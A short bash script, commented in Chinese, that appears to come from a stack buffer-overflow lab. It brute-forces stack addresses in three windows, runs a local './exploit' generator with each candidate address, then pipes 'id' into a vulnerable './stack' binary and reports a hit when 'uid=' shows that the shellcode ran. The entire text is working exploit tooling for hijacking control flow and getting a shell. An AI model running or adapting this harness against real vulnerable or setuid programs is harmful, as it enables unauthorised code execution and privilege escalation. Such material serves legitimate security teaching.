#!/bin/bash
# 在 /tmp 里扫栈地址：先看能不能跳进雪橇（出现 uid= 即说明 shellcode 起来了）
cd /tmp || exit 1
for lo in 0xfffff000 0xffffe000 0xffffd000; do
    for i in $(seq 0 4 4092); do
        a=$(printf '0x%08x' $((lo + i)))
        ./exploit "$a" >/dev/null 2>&1
        out=$(echo id | ./stack 2>/dev/null)
        case "$out" in
            *uid=*)
                echo "HIT $a"
                echo "$out"
                exit 0
                ;;
        esac
    done
    echo "window done: $lo"
done
echo "NO HIT"
